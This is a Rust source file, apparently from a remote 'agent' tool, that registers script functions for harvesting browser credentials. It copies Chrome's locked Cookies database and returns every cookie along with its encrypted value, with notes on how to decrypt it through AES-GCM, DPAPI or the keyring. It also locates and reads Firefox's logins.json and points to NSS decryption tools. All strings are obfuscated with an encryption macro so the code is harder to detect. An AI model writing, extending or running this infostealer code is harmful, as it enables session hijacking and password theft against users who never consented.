// src/agent/scripting/browser.rs
use rhai::Engine;
#[cfg(feature = "dep-cred-native")]
use std::fs;
use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── dep-cred-native gate ────────────────────────────────────────────────
// Browser vault natives (cookie/login readers). Feature ON: the real impl
// below. Feature OFF (skeleton): DEP_MISSING stubs (dep id "credpack").

/// Register the browser vault group on `engine`: the real natives when the group
/// is active (compiled-in feature, or the credpack dep installed -
/// fix/dep-chunk-stage), otherwise DEP_MISSING stubs.
pub fn register(engine: &mut Engine) {
    #[cfg(feature = "dep-cred-native")]
    if super::depstub::group_active(super::depstub::GROUP_CRED) {
        return register_real(engine);
    }
    register_stub(engine);
}

/// The real natives. Only compiled with the dep-cred-native feature
/// .
#[cfg(feature = "dep-cred-native")]
pub fn register_real(engine: &mut Engine) {

    // ── Chrome cookies ────────────────────────────────────────────────────────
    // Snapshots the Cookies SQLite database (plus WAL sidecars) to a temp
    // copy first - a running browser holds the original locked, and rows
    // still in the WAL would be invisible to a plain read-only open. The
    // `encrypted_value` column is returned as lowercase hex; pipe it through
    // internal_chrome_decrypt_v10/v11 (AES-GCM master key), internal_dpapi_decrypt
    // (legacy Windows blobs) or the linux-keyring AES path to recover plaintext.
    engine.register_fn(&aes_str!("internal_chrome_cookies"), |profile_path: &str| -> String {
        let db_path = if !profile_path.is_empty() {
            format!("{}{}", profile_path.trim_end_matches('/'), aes_str!("/Cookies"))
        } else {
            default_chrome_cookies_path()
        };

        let snapshot = match super::crednative::sqlite_locked_read_bytes(&db_path) {
            Ok(b)  => b,
            Err(e) => return e,
        };

        super::crednative::with_temp_db(&snapshot, |conn| {
            let mut stmt = match conn.prepare(
                &aes_str!("SELECT host_key, name, path, is_secure, expires_utc, \
                        value, hex(encrypted_value) \
                 FROM cookies ORDER BY host_key LIMIT 5000"),
            ) {
                Ok(s)  => s,
                Err(e) => return Err(format!("{}{}", aes_str!("Error: "), e)),
            };

            let rows: Vec<serde_json::Value> = stmt
                .query_map([], |row| {
                    Ok(serde_json::json!({
                        aes_str!("host").as_str():            row.get::<_, String>(0).unwrap_or_default(),
                        aes_str!("name").as_str():            row.get::<_, String>(1).unwrap_or_default(),
                        aes_str!("path").as_str():            row.get::<_, String>(2).unwrap_or_default(),
                        aes_str!("secure").as_str():          row.get::<_, bool>(3).unwrap_or(false),
                        aes_str!("expires_utc").as_str():     row.get::<_, i64>(4).unwrap_or(0),
                        aes_str!("value").as_str():           row.get::<_, String>(5).unwrap_or_default(),
                        aes_str!("encrypted_value").as_str(): row.get::<_, String>(6).unwrap_or_default(),
                    }))
                })
                .ok()
                .map(|r| r.filter_map(|v| v.ok()).collect())
                .unwrap_or_default();

            Ok(serde_json::to_string(&rows).unwrap_or("[]".into()))
        })
        .unwrap_or_else(|e| e)
    });

    // ── Firefox logins ────────────────────────────────────────────────────────
    // Returns the raw contents of logins.json. Credentials are encrypted with
    // NSS (3DES-CBC); decrypt with the mozilla-decrypt library or the
    // `firefox_decrypt` tool using the profile's key4.db + cert9.db.
    engine.register_fn(&aes_str!("internal_firefox_logins"), |profile_path: &str| -> String {
        let logins_file = if !profile_path.is_empty() {
            format!("{}{}", profile_path.trim_end_matches('/'), aes_str!("/logins.json"))
        } else {
            find_firefox_logins()
        };

        if logins_file.is_empty() {
            return aes_str!("Error: logins.json not found — pass the profile directory explicitly");
        }
        fs::read_to_string(&logins_file).unwrap_or_else(|e| format!("{}{}", aes_str!("Error: "), e))
    });
}

/// Skeleton stubs: every gated name returns DEP_MISSING:credpack.
fn register_stub(engine: &mut Engine) {
    let d = super::depstub::DEP_CREDPACK;
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_chrome_cookies"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("internal_firefox_logins"));
}

// ─────────────────────────────────────────────────────────────────────────────
// Platform-specific default path resolution
// ─────────────────────────────────────────────────────────────────────────────

#[cfg(feature = "dep-cred-native")]
fn default_chrome_cookies_path() -> String {
    #[cfg(target_os = "windows")]
    {
        format!("{}{}", std::env::var(aes_str!("USERPROFILE")).unwrap_or_default(), aes_str!("\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Network\\Cookies"))
    }
    #[cfg(target_os = "linux")]
    {
        format!("{}{}", std::env::var(aes_str!("HOME")).unwrap_or_default(), aes_str!("/.config/google-chrome/Default/Cookies"))
    }
    #[cfg(target_os = "macos")]
    {
        format!("{}{}", std::env::var(aes_str!("HOME")).unwrap_or_default(), aes_str!("/Library/Application Support/Google/Chrome/Default/Cookies"))
    }
    #[cfg(not(any(target_os = "windows", target_os = "linux", target_os = "macos")))]
    String::new()
}

#[cfg(feature = "dep-cred-native")]
fn find_firefox_logins() -> String {
    // APPDATA already points at ...\AppData\Roaming - appending the full
    // relative path again doubles it and the profile scan finds nothing.
    #[cfg(target_os = "windows")]
    let base = format!("{}{}", std::env::var(aes_str!("APPDATA")).unwrap_or_default(), aes_str!("\\Mozilla\\Firefox\\Profiles"));
    #[cfg(not(target_os = "windows"))]
    let base = format!("{}{}", std::env::var(aes_str!("HOME")).unwrap_or_default(), aes_str!("/.mozilla/firefox"));

    fs::read_dir(&base)
        .ok()
        .and_then(|rd| {
            rd.flatten()
                .map(|e| e.path().join(aes_str!("logins.json")))
                .find(|p| p.exists())
                .map(|p| p.to_string_lossy().to_string())
        })
        .unwrap_or_default()
}